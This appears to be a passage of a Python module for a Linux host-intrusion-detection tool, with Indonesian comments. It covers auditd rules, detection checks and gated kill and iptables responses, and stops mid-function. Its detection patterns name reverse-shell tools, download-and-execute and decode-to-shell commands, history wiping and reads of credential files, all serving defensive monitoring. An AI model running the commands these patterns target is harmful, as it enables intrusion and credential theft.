"""
monitor.py — Scheduler kontinyu, aturan lanjutan, notifikasi & respons aktif.
Berjalan sebagai thread daemon agar deteksi mengalir meski UI tak dibuka:
  tick() = db.snapshot() (rule ringan) + rule berat (auditd, portscan, sudo,
           lonjakan koneksi) + kirim webhook untuk alert baru.

Aksi respons aktif (Layer 4) dipanggil dari API (/api/action) dan di-audit
ke tabel `actions`:
  kill  : terminate_proc(pid, name)  -> kill -9
  block : block_ip(ip)               -> iptables -A INPUT -s IP -j DROP
"""
import hashlib
import ipaddress
import json
import os
import re
import shutil
import stat
import subprocess
import threading
import time
import urllib.request

import logcollector as lc
import db
import rules
import translations

_IPV4 = r"\d{1,3}(?:\.\d{1,3}){3}"
_EXE = re.compile(r'exe="([^"]+)"')

# Berkas kredensial yang dibaca = indikasi credential access (auditd -p r).
_CRED_PATHS = ("/etc/shadow", "/etc/gshadow", "/etc/sudoers")


# ========== Helper parse ==========
def _host(peer):
    """Ambil host dari '1.2.3.4:5555' / '[::1]:port' / '*:*'."""
    if not peer or peer == "?":
        return "?"
    if peer.startswith("["):
        end = peer.find("]")
        return peer[1:end] if end > 1 else "?"
    if peer.count(":") == 1 and not peer.endswith(":"):
        return peer.split(":")[0]
    return peer


def _audit_available():
    return lc.have("ausearch") and os.path.isdir("/var/log/audit")


_RULES_FILE = "/etc/audit/rules.d/nightwatch.rules"

# execve/execveat (x86_64 59/322, aarch64 221/281). Tanpa rule ini auditd tak
# pernah menulis record EXECVE, sehingga argv selalu kosong dan deteksi
# command/URL (termasuk IoC domain) tak bisa mencocokkan apa pun.
_EXEC_RULES = ("-a always,exit -F arch=b64 -S execve -S execveat -F key=nw_exec\n"
               "-a always,exit -F arch=b32 -S execve -S execveat -F key=nw_exec\n")


def _persist_audit_rules(paths):
    """Tulis rule execve + watch ke rules.d agar bertahan lintas reboot (root)."""
    if os.geteuid() != 0 or not paths:
        return
    if not os.path.isdir(os.path.dirname(_RULES_FILE)):
        return
    try:
        with open(_RULES_FILE, "w") as f:
            f.write("# dikelola NightWatch — jangan edit manual\n")
            f.write(_EXEC_RULES)
            for p in paths:
                f.write(f"-w {p} -p wa -k nw_watch\n")
            for p in _CRED_PATHS:
                if os.path.exists(p):
                    f.write(f"-w {p} -p r -k nw_cred\n")
    except OSError as e:
        db.log_action("scheduler", "audit_rules", _RULES_FILE, f"gagal tulis: {e}")
        return
    if lc.have("augenrules"):
        lc.run(["augenrules", "--load"])


# ========== Deny-list persisten (IP/proses/path) ==========
_DENYLIST_FILE = os.environ.get("NW_DENYLIST_FILE",
                                os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                             "denylist.json"))


def _actions_allowed():
    """Gerbang aksi destruktif: NW_ALLOW_ACTIONS / setelan /settings."""
    return db.setting("allow_actions",
                      "1" if os.environ.get("NW_ALLOW_ACTIONS", "0") == "1"
                      else "0") == "1"


def _auto_allowed():
    """Gerbang auto-response playbook (butuh actions juga aktif)."""
    return _actions_allowed() and db.setting(
        "auto_response", os.environ.get("NW_AUTO_RESPONSE", "0")) == "1"


def load_denylist():
    data = rules._load_file(_DENYLIST_FILE)
    data = data if isinstance(data, dict) else {}
    return {
        "ips": set(str(x) for x in data.get("ips") or []),
        "procs": set(str(x) for x in data.get("procs") or []),
        "paths": set(str(x) for x in data.get("paths") or []),
    }


def save_denylist(d):
    """Tulis deny-list (validasi ketat) + simpan untuk reload saat start."""
    ips = [x for x in sorted(d.get("ips", ())) if _valid_ip(x)]
    procs = [x for x in sorted(d.get("procs", ())) if re.fullmatch(r"[\w.-]{1,64}", x)]
    paths = [x for x in sorted(d.get("paths", ())) if os.path.isabs(x)]
    rules._atomic_write(_DENYLIST_FILE, {"ips": ips, "procs": procs, "paths": paths})
    return _DENYLIST_FILE


def reload_denylist():
    """Terapkan ulang deny-list setelah start/reboot (iptables runtime hilang)."""
    if not _actions_allowed():
        return
    d = load_denylist()
    for ip in d["ips"]:
        block_ip(ip, actor="auto")
    enforce_denylist_procs(d["procs"])


def enforce_denylist_procs(procs):
    """Bunuh proses di deny-list yang terlihat di exec_events terakhir."""
    if not procs:
        return
    allow = rules.load_allowlist()["procs"]
    for e in db.recent_exec_events(15):
        comm = e.get("comm") or ""
        if comm in procs and comm not in allow:
            terminate_proc(e["pid"], comm, actor="auto")
            return


# ========== Kill process tree ==========
def _live_children(pid):
    pids = []
    for line in lc.run(["ps", "-o", "pid=", "--ppid", str(pid)], use_sudo=True):
        line = line.strip()
        if line.isdigit() and int(line) > 1:
            pids.append(int(line))
    return pids


def _all_descendants(pid):
    """Keturunan langsung (ps) + keturunan dari exec_events (15 menit)."""
    found = set(db.exec_descendants(pid))
    frontier, seen = [pid], set()
    while frontier and len(seen) < 64:
        p = frontier.pop(0)
        if p in seen:
            continue
        seen.add(p)
        for k in _live_children(p):
            if k not in seen:
                found.add(k)
                frontier.append(k)
    return sorted(found, reverse=True)   # anak dulu, induk terakhir


# ========== Notifikasi webhook (Slack / Discord / Telegram) ==========
def _send_webhook(text):
    url = db.setting("webhook_url", db.WEBHOOK_URL)
    if not url:
        return
    data = json.dumps({"text": text}).encode("utf-8")
    req = urllib.request.Request(url, data=data,
                                 headers={"Content-Type": "application/json"})
    try:
        urllib.request.urlopen(req, timeout=5).read()
    except Exception as e:  # gagal kirim jangan mematahkan loop
        db.log_action("web", "webhook", "send", f"gagal: {e}")


def notify_new_alerts():
    """Kirim webhook untuk setiap alert baru (id > terakhir terkirim)."""
    row = db._execute("SELECT value FROM meta WHERE key='last_notified_id'")
    last = int(row[0][0]) if row else 0
    rows = db._execute(
        "SELECT id,severity,rule,message FROM alerts WHERE id>? ORDER BY id",
        (last,),
    )
    for rid, sev, rule, msg in rows:
        _send_webhook(f"[{sev.upper()}] {msg} (rule: {rule})")
        last = rid
    if rows:
        db._execute(
            "INSERT OR REPLACE INTO meta(key,value) VALUES('last_notified_id',?)",
            (str(last),),
        )


def react_new_alerts():
    """Auto-response playbook (allowlist-guarded).

    ssh_bruteforce -> auto-block IP; execve_suspicious -> auto-kill tree;
    file_integrity pada path denylist -> auto-quarantine. Nonaktif default
    (NW_AUTO_RESPONSE) dan butuh NW_ALLOW_ACTIONS=1.
    """
    if not _auto_allowed():
        return
    row = db._execute("SELECT value FROM meta WHERE key='last_response_id'")
    last = int(row[0][0]) if row else 0
    rows = db._execute(
        "SELECT id,rule,detail FROM alerts WHERE id>? ORDER BY id", (last,))
    allow = rules.load_allowlist()
    deny = load_denylist()
    for rid, rule, detail in rows:
        if rule in allow["rules"]:
            continue
        if rule == "ssh_bruteforce":
            for ip in sorted(set(re.findall(_IPV4, detail or ""))):
                if _valid_ip(ip) and ip not in allow["ips"]:
                    block_ip(ip, actor="auto")
        elif rule == "execve_suspicious":
            for e in db.recent_exec_events(15):
                exe = e.get("exe") or ""
                if re.match(r"^/(?:tmp|dev/shm|var/tmp|run)/", exe) \
                        and (e.get("comm") or "") not in allow["procs"]:
                    terminate_proc(e["pid"], e.get("comm") or "?", actor="auto")
                    break
        elif rule == "file_integrity" and deny["paths"]:
            for part in (detail or "").split("; "):
                path = part.partition(":")[2]
                if path in deny["paths"]:
                    quarantine_file(path, actor="auto")
        last = rid
    if rows:
        db._execute(
            "INSERT OR REPLACE INTO meta(key,value) VALUES('last_response_id',?)",
            (str(last),),
        )

# ========== Aturan lanjutan ==========
def check_file_access():
    """Delta file-access via auditd (data sensitif diubah/di-access)."""
    if not _audit_available():
        return
    paths = [p.strip() for p in db.setting("auditd_watch_path", db.AUDITD_WATCH_PATH).split(",") if p.strip()]
    if not paths:
        return
    # pasang rule auditd sekali (runtime), ingat di meta
    row = db._execute("SELECT value FROM meta WHERE key='audit_watchers'")
    done = set(json.loads(row[0][0])) if row else set()
    for p in paths:
        if p in done:
            continue
        existing = " ".join(lc.run(["auditctl", "-l"], use_sudo=True))
        if f"-w {p}" in existing:
            done.add(p)
            continue
        out = lc.run(["auditctl", "-w", p, "-p", "wa", "-k", "nw_watch"],
                     use_sudo=True)
        if not out:  # sukses = tidak ada output
            done.add(p)
    db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('audit_watchers',?)",
                (json.dumps(sorted(done)),))
    cur_paths = ",".join(sorted(done))
    prow = db._execute("SELECT value FROM meta WHERE key='audit_rules_paths'")
    if cur_paths and (not prow or prow[0][0] != cur_paths):
        _persist_audit_rules(sorted(done))
        db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('audit_rules_paths',?)",
                    (cur_paths,))
    if not done:
        return
    lines = lc.run(["ausearch", "-k", "nw_watch", "-ts", "today"], use_sudo=True)
    count = len(lines)
    base = db._execute("SELECT value FROM meta WHERE key='audit_watch_count'")
    prev = int(base[0][0]) if base else None
    db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('audit_watch_count',?)",
                (str(count),))
    if prev is None or count <= prev:  # baseline pertama, atau tak ada pertumbuhan
        return
    exes = sorted({m.group(1) for line in lines[-20:] for m in [_EXE.search(line)]
                   if m})
    db.add_alert("medium", "file_access",
                 translations.fmt("alert_file_access", n=count - prev,
                                  paths=", ".join(paths[:3])),
                 translations.fmt("detail_exe", exes=", ".join(exes or ["?"])))


def check_execve_suspicious(events=None):
    """Eksekusi binary dari direktori serba-bisa (/tmp, /dev/shm, /var/tmp)."""
    if events is None:
        if not _audit_available():
            return
        events = lc.exec_events("recent")
    allowed = rules.load_allowlist()["procs"]
    susp = [e for e in events
            if e.get("exe") and re.match(r"^/(?:tmp|dev/shm|var/tmp|run)/", e["exe"])
            and e.get("comm") not in allowed]
    if not susp:
        return
    detail = "; ".join(f"{e['exe']} {e['argv']}".strip() for e in susp[:5])
    db.add_alert("high", "execve_suspicious",
                 translations.fmt("alert_execve", n=len(susp)), detail)


_last_fim = 0.0


def check_file_integrity(changes=None):
    """Bandingkan hash file vs baseline pada interval FIM -> alert bila berubah.

    `changes` bisa di-inject (uji/unit); bila None ambil dari FIM sungguhan.
    Perubahan massal dalam satu pass = indikasi ransomware (rule terpisah).
    """
    global _last_fim
    if changes is None:
        now = time.monotonic()
        if now - _last_fim < db.setting_int("fim_interval", db.FIM_INTERVAL):
            return
        _last_fim = now
        paths = [p.strip() for p in db.setting("fim_paths", db.FIM_PATHS).split(",") if p.strip()]
        if not paths:
            return
        changes = db.fim_check(paths)
        allow = rules.load_allowlist()
        changes = [c for c in changes if not any(rx.search(c[1]) for rx in allow["paths"])]
    if not changes:
        return
    detail = "; ".join(f"{c}:{p}" for c, p, _ in changes[:8])
    db.add_alert("high", "file_integrity",
                 translations.fmt("alert_fim", n=len(changes)), detail)
    if len(changes) >= db.RANSOM_THRESHOLD:
        db.add_alert("high", "ransomware_burst",
                     translations.fmt("alert_ransomware", n=len(changes)), detail)


def check_portscan():
    """IP yang tersambung ke > PORTSCAN_MAXPORTS port lokal kita -> suspek scan."""
    net = lc.network()
    allowed = rules.load_allowlist()["ips"]
    counts = {}
    for r in db._parse(net.get("established") or []):
        home = _host(r["peer"])
        if home in ("?", "*", "0.0.0.0") or home in allowed:
            continue
        counts.setdefault(home, set()).add(r["local"])
    suspects = {h: ps for h, ps in counts.items() if len(ps) > db.PORTSCAN_MAXPORTS}
    for h, ps in list(suspects.items()):
        db.add_alert("high", "portscan",
                     translations.fmt("alert_portscan", ip=h, n=len(ps)),
                     translations.fmt("detail_local_ports",
                                      ports=", ".join(sorted(ps)[:10])))


def check_sudo_burst():
    if not lc.have("journalctl"):
        return
    out = lc.run(["journalctl", "--since", db.SUDO_WINDOW, "-g", "sudo:",
                  "--no-pager", "-n", "2000"])
    sudo = [l for l in out if "sudo:" in l]
    if len(sudo) >= db.SUDO_THRESHOLD:
        cmds = sorted({re.search(r"(sudo:.+)$", l).group(1) for l in sudo
                       if re.search(r"(sudo:.+)$", l)})[:5]
        db.add_alert("medium", "sudo_burst",
                     translations.fmt("alert_sudo_burst", n=len(sudo),
                                      window=db.SUDO_WINDOW),
                     "; ".join(cmds) if cmds else None)


def check_conn_spike():
    """Per-IP: jendela kini vs rata-rata harian -> alert bila >> baseline."""
    cur = {}
    allowed = rules.load_allowlist()["ips"]
    rows = db._execute(
        "SELECT peer FROM network_events WHERE ts >= datetime('now','localtime',?)",
        (f"-{db.BASELINE_MINS} minutes",),
    )
    for (peer,) in rows:
        h = _host(peer)
        if h in ("?", "*", "0.0.0.0") or h in allowed:
            continue
        cur[h] = cur.get(h, 0) + 1
    if not cur:
        return
    for h, cnt in list(cur.items()):
        avg = db._execute(
            "SELECT COUNT(*)/? FROM network_events WHERE peer LIKE ?",
            (db.EVENT_RETENTION_DAYS, f"{h}:%"),
        )[0][0]
        if avg and cnt >= avg * db.BASELINE_FACTOR and cnt >= 10:
            db.add_alert("medium", "conn_spike",
                         translations.fmt("alert_conn_spike", ip=h, n=cnt,
                                          mins=db.BASELINE_MINS, avg=int(avg)))


# ========== Reverse shell & aturan eksternal ==========
_SHELL_RE = re.compile(r"(?:^|/)(sh|bash|dash|zsh|nc|ncat|socat|python\d?|perl|php|ruby)$")
_LOOPBACK = ("127.", "::1", "localhost")


def _is_external(peer):
    h = _host(peer)
    return h not in ("?", "*", "0.0.0.0") and not h.startswith(_LOOPBACK)


def check_reverse_shell():
    """Shell/net-tool yang punya koneksi keluar = indikasi reverse shell."""
    shells = {e["pid"]: e for e in db.recent_exec_events(15)
              if e.get("pid") and _SHELL_RE.search(e.get("exe") or e.get("comm") or "")}
    if not shells:
        return
    for c in db.recent_connections_since(15):
        if c.get("pid") in shells and _is_external(c["peer"]):
            e = shells[c["pid"]]
            db.add_alert("high", "reverse_shell",
                         translations.fmt("alert_reverse_shell",
                                          proc=e.get("comm") or e.get("exe") or "?",
                                          peer=c["peer"]),
                         f"{e.get('exe')} {e.get('argv')} -> {c['peer']}")


def _rule_source(src, minutes):
    if src == "exec":
        return [f"{e.get('exe','')} {e.get('argv','')}".strip()
                for e in db.recent_exec_events(minutes)]
    if src == "network":
        return [f"{c.get('proc','')} {c.get('local','')} {c.get('peer','')}".strip()
                for c in db.recent_connections_since(minutes)]
    if src == "journal":
        return lc.run(["journalctl", "--since", f"-{minutes} min",
                       "--no-pager", "-n", "1000"])
    return []


def check_external_rules():
    """Evaluasi rule dari berkas eksternal (rules.json / rules.yml)."""
    defined = rules.load_rules()
    if not defined:
        return
    allow = rules.load_allowlist()
    cache = {}
    for r in defined:
        if not r.get("name") or r.get("name") in allow["rules"]:
            continue
        window = int(r.get("window", 15))
        key = (r.get("source"), window)
        if key not in cache:
            cache[key] = _rule_source(r.get("source"), window)
        hits = [v for v in cache[key] if rules.matches(r, v)]
        if len(hits) >= int(r.get("threshold", 1)):
            db.add_alert(r.get("severity", "medium"), r["name"],
                         r.get("message") or r["name"],
                         "; ".join(sorted(set(hits))[:5]))


# ========== Command & URL mencurigakan ==========
_URL_RE = re.compile(r"(?i)\bhttps?://([^\s/\"'<>]+)")
_SUSPECT_TLD = (".tk", ".ml", ".ga", ".cf", ".gq", ".top", ".xyz", ".click",
                ".work", ".rest", ".onion")

# (pola pada argv, kunci label i18n, severity) — urut dari paling berbahaya
_CMD_PATTERNS = [
    (re.compile(r"(?i)\|\s*(?:ba|da|z|k)?sh\b"), "cmd_pipe_shell", "high"),
    (re.compile(r"(?i)\b(?:base64|xxd)\b[^|]*\|\s*(?:ba|z)?sh"), "cmd_decode_exec", "high"),
    (re.compile(r"(?i)\bnc(?:at)?\b[^\n]*\s-e\b"), "cmd_netcat_e", "high"),
    (re.compile(r"(?i)\bsocat\b[^\n]*\b(?:exec|system):"), "cmd_socat_exec", "high"),
    (re.compile(r"(?i)\b(?:curl|wget)\b[^\n]*\|\s*(?:ba|z)?sh"), "cmd_download_exec", "high"),
    (re.compile(r"(?i)\bawk\b[^\n]*\bsystem\s*\("), "cmd_awk_system", "medium"),
    (re.compile(r"(?i)\bopenssl\b[^\n]*s_client\b[^\n]*-connect"), "cmd_openssl_sclient", "medium"),
    (re.compile(r"(?i)\bhistory\s+-c\b|>\s*~?/\.(?:bash|zsh)_history\b"), "cmd_history", "medium"),
    (re.compile(r"(?i)\b(?:curl|wget)\b[^\n]*\s(?:-o|--output|-O)\s*\S*(?:/tmp|/dev/shm|/var/tmp|/run)/"),
     "cmd_download_tmp", "medium"),
    (re.compile(r"(?i)\bchmod\s+[0-7]*x[0-7]*\b[^\n]*/tmp/"), "cmd_chmod_tmp", "medium"),
    (re.compile(r"(?i)\b(?:wget|curl)\b[^\n]*\s(?:-k|--no-check-certificate|--insecure)\b"),
     "cmd_tls_insecure", "low"),
]


def _dga_like(host):
    """Domain panjang dengan banyak digit / sedikit vokal -> indikasi DGA."""
    label = host.split(".")[0]
    if len(label) < 12:
        return False
    digits = sum(c.isdigit() for c in label)
    vowels = sum(c in "aeiou" for c in label)
    return digits / len(label) > 0.25 or vowels / len(label) < 0.15


_RANK = {"high": 3, "medium": 2, "low": 1}


def check_suspicious_command():
    """Command tak biasa dari argv: pipe ke shell, download payload, eksekusi di /tmp.

    Ambil yang paling berbahaya dalam jendela; cooldown add_alert meredam sisanya.
    """
    allow = rules.load_allowlist()["procs"]
    best = None
    for e in db.recent_exec_events(15):
        if (e.get("comm") or "") in allow:
            continue
        argv = (e.get("argv") or "").strip()
        if not argv:
            continue
        for rx, key, sev in _CMD_PATTERNS:
            if rx.search(argv):
                if best is None or _RANK[sev] > best[0]:
                    best = (_RANK[sev], sev, key, f"{e.get('comm')}: {argv[:300]}")
                break
    if best:
        _, sev, key, detail = best
        db.add_alert(sev, "suspicious_command",
                     translations.fmt("alert_suspicious_cmd", label=translations.get(key)),
                     detail)


def check_suspicious_url():
    """URL mencurigakan di argv: cocok IoC, IP mentah, TLD abuse, atau domain acak (DGA)."""
    iocs = rules.load_iocs()
    best = None
    for e in db.recent_exec_events(15):
        argv = e.get("argv") or ""
        for raw in _URL_RE.findall(argv):
            host = raw.split("@")[-1].split(":")[0].lower()
            if not host:
                continue
            if host in iocs["domains"] or any(rx.search(host) for rx in iocs["regex"]):
                rank, sev, reason = 4, "high", "url_reason_ioc"
            elif _valid_ip(host):
                rank, sev, reason = 3, "high", "url_reason_ip"
            elif host.endswith(_SUSPECT_TLD):
                rank, sev, reason = 2, "medium", "url_reason_tld"
            elif _dga_like(host):
                rank, sev, reason = 1, "medium", "url_reason_dga"
            else:
                continue
            if best is None or rank > best[0]:
                best = (rank, sev, host, reason, f"{e.get('comm')}: {argv[:300]}")
    if best:
        _, sev, host, reason, detail = best
        db.add_alert(sev, "suspicious_url",
                     translations.fmt("alert_suspicious_url", host=host,
                                      reason=translations.get(reason)), detail)


def check_ioc_connection():
    """Koneksi keluar ke IP yang ada di daftar threat-intel lokal."""
    ips = rules.load_iocs()["ips"]
    if not ips:
        return
    allowed = rules.load_allowlist()["ips"]
    for c in db.recent_connections_since(15):
        h = _host(c["peer"])
        if h in allowed:
            continue
        if h in ips:
            db.add_alert("high", "ioc_connection",
                         translations.fmt("alert_ioc_conn", ip=h, proc=c.get("proc") or "?"),
                         f"{c.get('proc')} -> {c['peer']}")
            return


# ========== P1: deteksi behavioral ==========
def _cred_watch_paths():
    """Path kredensial yang ada di sistem (shadow/sudoers + private key SSH)."""
    paths = [p for p in _CRED_PATHS if os.path.exists(p)]
    for h in lc._homes():
        for key in ("id_rsa", "id_ed25519", "id_ecdsa", "id_dsa"):
            p = os.path.join(h, ".ssh", key)
            if os.path.isfile(p):
                paths.append(p)
    return paths


def _parse_cred(lines):
    """Gabung record SYSCALL+PATH per audit-id -> event baca kredensial.

    Tiap event: auid/uid (siapa), comm/exe (proses apa), pid, paths (file mana).
    """
    events = {}
    for line in lines:
        m = lc._AUDIT_ID.search(line)
        if not m:
            continue
        seq = int(m.group(2))
        km = re.match(r"type=(\w+)", line)
        kname = km.group(1) if km else ""
        fields = dict(lc._KV.findall(line))
        ev = events.setdefault(seq, {"seq": seq})
        if kname == "SYSCALL":
            for k in ("auid", "uid", "pid", "ppid"):
                if fields.get(k, "").isdigit():
                    ev[k] = int(fields[k])
            ev["comm"] = lc._decode(fields.get("comm", ""))
            ev["exe"] = lc._decode(fields.get("exe", ""))
        elif kname == "PATH":
            name = lc._decode(fields.get("name", ""))
            if name and name != "(null)":
                ev.setdefault("paths", []).append(name)
    return list(events.values())


def _cred_line(ev):
    """Satu baris ringkas: siapa (auid/uid) -> proses apa -> file mana."""
    who = ev.get("auid", ev.get("uid", "?"))
    proc = ev.get("comm") or os.path.basename(ev.get("exe") or "") or "?"
    return (f"auid={who} uid={ev.get('uid', '?')} {proc}({ev.get('pid', '?')}) "
            f"-> {', '.join(ev.get('paths') or []) or '?'}")


def check_credential_access(lines=None):
    """Baca berkas kredensial (auditd watch read `-p r`, key `nw_cred`).

    Delta jumlah event vs pemeriksaan sebelumnya -> alert `credential_access`.
    Detail alert = satu baris per akses: `auid/uid proses(pid) -> file`.
    `lines` bisa di-inject untuk uji tanpa auditd.
    """
    if lines is None:
        if not _audit_available():
            return
        row = db._execute("SELECT value FROM meta WHERE key='cred_watchers'")
        done = set(json.loads(row[0][0])) if row else set()
        for p in _cred_watch_paths():
            if p in done:
                continue
            if not lc.run(["auditctl", "-w", p, "-p", "r", "-k", "nw_cred"], use_sudo=True):
                done.add(p)
        db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('cred_watchers',?)",
                    (json.dumps(sorted(done)),))
        if not done:
            return
        lines = lc.run(["ausearch", "-k", "nw_cred", "-ts", "today"], use_sudo=True)
    events = _parse_cred(lines)
    seqs = [e["seq"] for e in events]
    row = db._execute("SELECT value FROM meta WHERE key='cred_seq'")
    last = int(row[0][0]) if row else None
    if last is not None and seqs and max(seqs) < last:   # auditd restart / seq wrap
        last = None
    if seqs:
        db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('cred_seq',?)",
                    (str(max(seqs)),))
    if last is None:                                     # baseline pertama: senyap
        return
    allow = rules.load_allowlist()["procs"]
    new = [e for e in events if e["seq"] > last
           and os.path.basename(e.get("comm") or e.get("exe") or "") not in allow]
    if not new:
        return
    detail = "\n".join(_cred_line(e) for e in new[-10:])
    db.add_alert("high", "credential_access",
                 translations.fmt("alert_cred", n=len(new),
                                  paths=", ".join(_CRED_PATHS)),
                 detail)


_PERSIST_DIRS = {
    "systemd": ("/etc/systemd/system", "/etc/systemd/user"),
    "cron": ("/etc/cron.d", "/var/spool/cron/crontabs",
             "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly"),
    "profile.d": ("/etc/profile.d",),
}


def _passwd_users():
    users = set()
    try:
        with open("/etc/passwd") as f:
            for line in f:
                name = line.split(":", 1)[0].strip()
                if name:
                    users.add(name)
    except OSError:
        pass
    return users


def _persistence_inventory():
    """Inventaris titik autostart: systemd/cron/sudoers/authorized_keys/user/ld.preload."""
    inv = {}
    for kind, dirs in _PERSIST_DIRS.items():
        items = set()
        for d in dirs:
            try:
                items.update(os.path.join(d, n) for n in os.listdir(d) if not n.startswith("."))
            except OSError:
                pass
        inv[kind] = items
    inv["sudoers"] = {os.path.join("/etc/sudoers.d", n) for n in
                      (os.listdir("/etc/sudoers.d") if os.path.isdir("/etc/sudoers.d") else [])}
    inv["users"] = _passwd_users()
    inv["authorized_keys"] = {p for p in (os.path.join(h, ".ssh", "authorized_keys")
                                          for h in lc._homes()) if os.path.isfile(p)}
    inv["preload"] = {"/etc/ld.so.preload"} if os.path.exists("/etc/ld.so.preload") else set()
    return inv


def check_persistence(inventory=None):
    """Deteksi titik autostart baru (T1543/T1053/T1098) vs baseline.

    Run pertama hanya menyimpan baseline (senyap). `inventory` bisa di-inject.
    """
    inv = inventory if inventory is not None else _persistence_inventory()
    row = db._execute("SELECT value FROM meta WHERE key='persist_inv'")
    prev = json.loads(row[0][0]) if row else None
    db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES('persist_inv',?)",
                (json.dumps({k: sorted(v) for k, v in inv.items()}),))
    if prev is None:
        return
    added = [f"{kind}:{item}"
             for kind, cur in inv.items()
             for item in sorted(set(cur) - set(prev.get(kind, [])))]
    if added:
        db.add_alert("high", "persistence",
                     translations.fmt("alert_persist", n=len(added)),
                     "; ".join(added[:8]))


_SUID_DIRS = ("/usr/bin", "/usr/sbin", "/bin", "/sbin", "/usr/local/bin",
              "/usr/local/sbin", "/tmp", "/var/tmp", "/dev/shm")
_last_rootcheck = 0.0
_ROOTCHECK_INTERVAL = 300          # detik antar pemindaian integritas host


def _suid_set(dirs=None):
    """Himpunan 'path:mode' file ber-bit SUID/SGID pada dir penting."""
    out = set()
    for d in (dirs if dirs is not None else _SUID_DIRS):
        try:
            for dp, _, files in os.walk(d):
                for n in files:
                    p = os.path.join(dp, n)
                    try:
                        mode = os.lstat(p).st_mode
                    except OSError:
                        continue
                    if mode & (stat.S_ISUID | stat.S_ISGID):
                        out.add(f"{p}:{oct(mode & 0o7777)}")
        except OSError:
            pass
    return out


def _promisc_ifaces():
    """Interface jaringan ber-flag IFF_PROMISC (indikasi sniffing)."""
    out = []
    base = "/sys/class/net"
    try:
        for i in os.listdir(base):
            try:
                with open(os.path.join(base, i, "flags")) as f:
                    flags = int(f.read().strip(), 16)
            except (OSError, ValueError):
                continue
            if flags & 0x100:
                out.append(i)
    except OSError:
        pass
    return out


def _kernel_modules():
    return [l.split()[0] for l in lc.run(["lsmod"]) if l and not l.startswith("Module")]


def check_rootcheck(suid=None, modules=None, promisc=None):
    """Integritas host ala rootcheck: SUID/SGID baru, modul kernel baru, NIC promisc.

    Baseline disimpan saat run pertama (senyap). Parameter bisa di-inject utk uji.
    """
    global _last_rootcheck
    live = suid is None and modules is None and promisc is None
    if live:                                # walk SUID dir berat -> batasi interval
        now = time.monotonic()
        if now - _last_rootcheck < _ROOTCHECK_INTERVAL:
            return
        _last_rootcheck = now
    suid = _suid_set() if suid is None else set(suid)
    modules = set(_kernel_modules() if modules is None else modules)
    promisc = _promisc_ifaces() if promisc is None else list(promisc)
    for key, cur, rule, sev, label in (
            ("suid_base", suid, "suid_change", "high", "alert_suid"),
            ("mod_base", modules, "kernel_module", "medium", "alert_module")):
        row = db._execute("SELECT value FROM meta WHERE key=?", (key,))
        prev = set(json.loads(row[0][0])) if row else None
        db._execute("INSERT OR REPLACE INTO meta(key,value) VALUES(?,?)",
                    (key, json.dumps(sorted(cur))))
        if prev is not None and cur - prev:
            db.add_alert(sev, rule, translations.fmt(label, n=len(cur - prev)),
                         "; ".join(sorted(cur - prev)[:8]))
    if promisc:
        db.add_alert("high", "promisc_nic",
                     translations.fmt("alert_promisc", ifaces=", ".join(sorted(promisc))),
                     translations.get("detail_promisc"))


# Server/app yang normal tak men-spawn shell; kalau melakukannya = sangat mencurigakan.
_SPAWN = re.compile(r"^(sh|bash|dash|zsh|ksh|nc|ncat|socat|python\d?|perl|ruby|php\d?|curl|wget)$")
_SERVER_PARENTS = {"nginx", "apache2", "httpd", "php-fpm", "php7-fpm", "php8-fpm",
                   "uwsgi", "gunicorn", "java", "tomcat", "catalina", "node",
                   "mysqld", "mariadbd", "postgres", "redis-server", "mongod",
                   "dockerd", "containerd-shim", "exim4", "postfix", "dovecot"}


def check_anomaly(events=None):
    """Parent-child tak lazim: web/db/mail server men-spawn shell/net-tool (T1059)."""
    if events is None:
        events = db.recent_exec_events(15)
    comm_by_pid = {e["pid"]: e.get("comm") for e in events if e.get("pid")}
    allow = rules.load_allowlist()["procs"]
    hits = []
    for e in events:
        child = e.get("comm") or ""
        parent = comm_by_pid.get(e.get("ppid")) or ""
        if child in allow:
            continue
        if parent in _SERVER_PARENTS and _SPAWN.match(child):
            hits.append(f"{parent}({e.get('ppid')})->{child}({e.get('pid')}): "
                        f"{(e.get('argv') or '')[:100]}")
    if hits:
        db.add_alert("high", "suspicious_parent",
                     translations.fmt("alert_parent", n=len(hits)),
                     "; ".join(hits[:5]))




# ========== Respons aktif ==========
_BLOCK_CHAIN = "NW_BLOCK"


def _valid_ip(ip):
    try:
        ipaddress.ip_address(ip)
        return True
    except (ValueError, TypeError):
        return False


def _iptables_rc(*args):
    """Jalankan iptables, kembalikan exit code (0 = sukses)."""
    cmd = ["iptables", *args]
    if os.geteuid() != 0:
        cmd = ["sudo", "-n"] + cmd
    try:
        return subprocess.run(cmd, capture_output=True, text=True,
                              timeout=10).returncode
    except Exception:
        return 1


def terminate_proc(pid, name="?", tree=True, actor="web"):
    try:
        pid = int(pid)
    except (TypeError, ValueError):
        pid = -1
    if pid <= 1 or pid == os.getpid():
        result = "pid tidak valid"
    else:
        targets = {pid}
        if tree:
            targets |= set(_all_descendants(pid))
        killed = []
        for p in sorted(targets, reverse=True):     # anak dulu, induk terakhir
            if p <= 1 or p == os.getpid():
                continue
            out = lc.run(["kill", "-9", str(p)], use_sudo=True)
            if not out:
                killed.append(p)
        result = (f"ok ({len(killed)} pid: {killed})"
                  if killed else "gagal membunuh")
    db.log_action(actor, "kill_tree" if tree else "kill_9",
                  f"{name}({pid})", result)
    return result


def block_ip(ip, actor="web"):
    """Tambah DROP ke chain NW_BLOCK agar tidak mengacak rule iptables lain.

    IP yang berhasil diblokir juga masuk deny-list sehingga diterapkan
    ulang saat start/reboot (iptables runtime hilang).
    """
    if not _valid_ip(ip):
        result = "IP tidak valid"
    elif ip in rules.load_allowlist()["ips"]:
        result = "IP di allowlist (ditolak)"
    elif not lc.have("iptables"):
        result = "iptables tidak tersedia"
    else:
        _iptables_rc("-N", _BLOCK_CHAIN)                        # buat bila belum ada
        if _iptables_rc("-C", "INPUT", "-j", _BLOCK_CHAIN) != 0:
            _iptables_rc("-A", "INPUT", "-j", _BLOCK_CHAIN)     # sambungkan sekali
        result = "ok" if _iptables_rc("-I", _BLOCK_CHAIN, "1", "-s", ip,
                                      "-j", "DROP") == 0 else "gagal"
    if result == "ok":
        d = load_denylist()
